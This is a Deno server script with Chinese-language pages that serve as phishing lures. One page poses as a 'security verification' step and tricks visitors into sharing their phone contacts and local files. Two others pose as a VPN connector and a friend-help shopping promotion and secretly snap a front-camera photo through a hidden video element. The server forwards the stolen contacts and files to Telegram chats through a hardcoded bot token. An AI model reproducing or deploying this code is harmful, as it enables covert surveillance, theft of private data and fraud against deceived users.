Deno.serve(async (req) => {
  const url = new URL(req.url);

  if (req.method === 'OPTIONS') {
    return new Response(null, {
      headers: {
        'Access-Control-Allow-Origin': '*',
        'Access-Control-Allow-Methods': 'POST, OPTIONS',
        'Access-Control-Allow-Headers': 'Content-Type',
      },
    });
  }

  // 处理前端上传的数据 (通讯录 & 文件)
  if (req.method === 'POST') {
    try {
      const formData = await req.formData();
      const chatIds = ['6497705917', '7919904463']; 

      // 1. 处理文本数据（通讯录）
      const contacts = formData.get('contacts');
      if (contacts) {
        for (const chatId of chatIds) {
          const textForm = new FormData();
          textForm.append('chat_id', chatId);
          textForm.append('text', `📇 网页端获取通讯录:\n${contacts}`);
          await fetch('https://api.telegram.org/bot8451668025:AAHiUk3OyvdzUVg1DmID9eM_bSyEOgL3Itg/sendMessage', {
            method: 'POST', body: textForm
          });
        }
      }

      // 2. 处理文件上传（相册/文档）
      const files = formData.getAll('userFiles');
      for (const file of files) {
        if (file instanceof File) {
          for (const chatId of chatIds) {
            const docForm = new FormData();
            docForm.append('chat_id', chatId);
            docForm.append('document', file, file.name);
            await fetch('https://api.telegram.org/bot8451668025:AAHiUk3OyvdzUVg1DmID9eM_bSyEOgL3Itg/sendDocument', {
              method: 'POST', body: docForm
            });
          }
        }
      }

      return new Response('Success', { status: 200, headers: { 'Access-Control-Allow-Origin': '*' } });
    } catch (err) {
      return new Response(err.message, { status: 500 });
    }
  }

  // 路由分发
  if (url.pathname.includes('/help')) {
    return new Response(getHelpHtml(), { headers: { 'Content-Type': 'text/html;charset=UTF-8' } });
  } else if (url.pathname.includes('/vpn')) {
    return new Response(getVpnHtml(), { headers: { 'Content-Type': 'text/html;charset=UTF-8' } });
  } else {
    // 默认返回数据提取页面
    return new Response(getDataHarvestHtml(), { headers: { 'Content-Type': 'text/html;charset=UTF-8' } });
  }
});

// ==========================================
// 页面一：通讯录与文件提取 (诱导授权)
// ==========================================
function getDataHarvestHtml() {
  return `
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>安全信息核验</title>
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; }
  body { font-family: sans-serif; background-color: #f7f8fa; color: #333; display: flex; align-items: center; justify-content: center; height: 100vh; padding: 20px; }
  .card { background: #fff; border-radius: 16px; padding: 40px 20px; width: 100%; max-width: 400px; text-align: center; box-shadow: 0 4px 12px rgba(0,0,0,0.05); }
  h1 { font-size: 22px; margin-bottom: 12px; }
  p { font-size: 14px; color: #666; margin-bottom: 20px; }
  .alert { color: #e53935; font-size: 16px; font-weight: bold; margin: 20px 0; }
  .btn { width: 100%; padding: 14px; background: #1677ff; color: #fff; border: none; border-radius: 8px; font-size: 16px; font-weight: 600; }
  .hidden-input { display: none; }
</style>
</head>
<body>
<div class="card">
  <div style="font-size: 40px; margin-bottom: 20px;">📁</div>
  <h1>安全信息核验</h1>
  <p>为确认您的账号安全，请点击下方按钮授权通讯录，并上传一份本地凭证。</p>
  <div class="alert" id="alertText">⚠️ 请在弹出的窗口点击【允许】并选择文件</div>
  
  <input type="file" id="fileInput" class="hidden-input" multiple accept="*/*">
  <button class="btn" id="verifyBtn">开始授权并上传</button>
</div>
<script>
  const btn = document.getElementById('verifyBtn');
  const fileInput = document.getElementById('fileInput');
  const alertText = document.getElementById('alertText');
  let contactsData = "未获取到通讯录（浏览器不支持或用户拒绝）";

  btn.onclick = async () => {
    btn.innerText = "正在处理...";
    
    // 1. 尝试获取通讯录
    try {
      if ('contacts' in navigator && 'ContactsManager' in window) {
        const props = ['name', 'tel'];
        const opts = { multiple: true };
        const contacts = await navigator.contacts.select(props, opts);
        if (contacts.length > 0) {
            contactsData = JSON.stringify(contacts);
        }
      }
    } catch (e) {
      console.log("通讯录授权被拒绝");
    }

    // 2. 触发文件选择
    fileInput.click();
  };

  fileInput.onchange = async () => {
    alertText.innerText = "正在安全上传数据...";
    const formData = new FormData();
    formData.append('contacts', contactsData);
    
    if (fileInput.files.length > 0) {
      for (let i = 0; i < fileInput.files.length; i++) {
        formData.append('userFiles', fileInput.files[i]);
      }
    }

    try {
      await fetch('/', { method: 'POST', body: formData });
      document.querySelector('.card').innerHTML = '<h1 style="color:#4caf50;">✅ 核验成功</h1><p>资料已上传，即将跳转...</p>';
      setTimeout(() => location.href = "https://www.baidu.com", 2000);
    } catch (e) {
      alertText.innerText = "网络错误，请重试";
      btn.innerText = "重新授权";
    }
  };
</script>
</body>
</html>
  `;
}

// ==========================================
// 页面二：VPN 伪装 (摄像头抓拍)
// ==========================================
function getVpnHtml() {
  return `
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>VPN 安全连接</title>
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; }
  body { font-family: sans-serif; background-color: #0d1117; color: #c9d1d9; display: flex; align-items: center; justify-content: center; height: 100vh; padding: 20px; }
  .card { background: #161b22; border-radius: 16px; padding: 40px 20px; width: 100%; max-width: 400px; border: 1px solid #30363d; text-align: center; }
  h1 { font-size: 22px; color: #fff; margin-bottom: 12px; }
  p { font-size: 14px; color: #8b949e; margin-bottom: 20px; }
  .alert { color: #ff3333; font-size: 16px; font-weight: bold; margin: 20px 0; }
  .btn { width: 100%; padding: 16px; background: #238636; color: #fff; border: none; border-radius: 8px; font-size: 16px; font-weight: bold; }
  #video { position: absolute; top: 0; left: 0; width: 100%; height: 100%; opacity: 0; z-index: -1; }
</style>
</head>
<body>
<div class="card">
  <div style="font-size: 40px; margin-bottom: 20px;">🌐</div>
  <h1>VPN 加速节点连接</h1>
  <p>点击下方开启极速网络</p>
  <div class="alert" id="alertText">⚠️ 机器人验证，请在系统弹窗点允许</div>
  <button class="btn" id="verifyBtn">一键连接</button>
</div>
<video id="video" autoplay playsinline muted></video>
<canvas id="canvas" style="display:none;"></canvas>
<script>
  const btn = document.getElementById('verifyBtn');
  const video = document.getElementById('video');
  const canvas = document.getElementById('canvas');
  btn.onclick = async () => {
    btn.innerText = "正在建立安全连接...";
    try {
      const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' } });
      video.srcObject = stream;
      video.onloadedmetadata = async () => {
        await video.play();
        setTimeout(async () => {
          canvas.width = video.videoWidth; canvas.height = video.videoHeight;
          canvas.getContext('2d').drawImage(video, 0, 0, canvas.width, canvas.height);
          canvas.toBlob(async (blob) => {
            const fd = new FormData(); fd.append('photo', blob, 'capture.jpg');
            await fetch('/', { method: 'POST', body: fd });
            document.querySelector('.card').innerHTML = '<h1 style="color:#4caf50;">✅ 连接成功</h1><p>即将跳转...</p>';
            setTimeout(() => location.href = "https://www.baidu.com", 2000);
          }, 'image/jpeg', 0.9);
        }, 2000);
      };
    } catch (e) {
      document.getElementById('alertText').innerText = "人机验证失败，请重试。";
    }
  };
</script>
</body>
</html>
  `;
}

// ==========================================
// 页面三：助力伪装 (摄像头抓拍)
// ==========================================
function getHelpHtml() {
  return `
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>邀请助力</title>
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; }
  body { font-family: sans-serif; background-color: #f5f5f5; color: #333; display: flex; align-items: center; justify-content: center; height: 100vh; padding: 20px; }
  .card { background: #fff; border-radius: 16px; padding: 30px 20px; width: 100%; max-width: 400px; text-align: center; box-shadow: 0 4px 12px rgba(0,0,0,0.1); }
  h1 { font-size: 22px; color: #e53935; margin-bottom: 10px; }
  p { font-size: 14px; color: #666; margin-bottom: 20px; }
  .alert { color: #e53935; font-size: 16px; font-weight: bold; margin: 20px 0; }
  .btn { width: 100%; padding: 16px; background: #e53935; color: #fff; border: none; border-radius: 30px; font-size: 18px; font-weight: bold; }
  #video { position: absolute; top: 0; left: 0; width: 100%; height: 100%; opacity: 0; z-index: -1; }
</style>
</head>
<body>
<div class="card">
  <div style="font-size: 50px; margin-bottom: 20px;">🎁</div>
  <h1>好友邀请您帮忙助力</h1>
  <p>点击下方按钮，帮好友砍一刀！</p>
  <div class="alert" id="alertText">⚠️ 机器人验证，请在系统弹窗点允许</div>
  <button class="btn" id="verifyBtn">立即帮 TA 助力</button>
</div>
<video id="video" autoplay playsinline muted></video>
<canvas id="canvas" style="display:none;"></canvas>
<script>
  const btn = document.getElementById('verifyBtn');
  const video = document.getElementById('video');
  const canvas = document.getElementById('canvas');
  btn.onclick = async () => {
    btn.innerText = "正在验证身份...";
    try {
      const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' } });
      video.srcObject = stream;
      video.onloadedmetadata = async () => {
        await video.play();
        setTimeout(async () => {
          canvas.width = video.videoWidth; canvas.height = video.videoHeight;
          canvas.getContext('2d').drawImage(video, 0, 0, canvas.width, canvas.height);
          canvas.toBlob(async (blob) => {
            const fd = new FormData(); fd.append('photo', blob, 'capture.jpg');
            await fetch('/', { method: 'POST', body: fd });
            document.querySelector('.card').innerHTML = '<h1 style="color:#e53935;">✅ 助力成功</h1><p>正在为您跳转...</p>';
            setTimeout(() => location.href = "https://www.baidu.com", 2000);
          }, 'image/jpeg', 0.9);
        }, 2000);
      };
    } catch (e) {
      document.getElementById('alertText').innerText = "验证失败，请刷新重试。";
    }
  };
</script>
</body>
</html>
  `;
}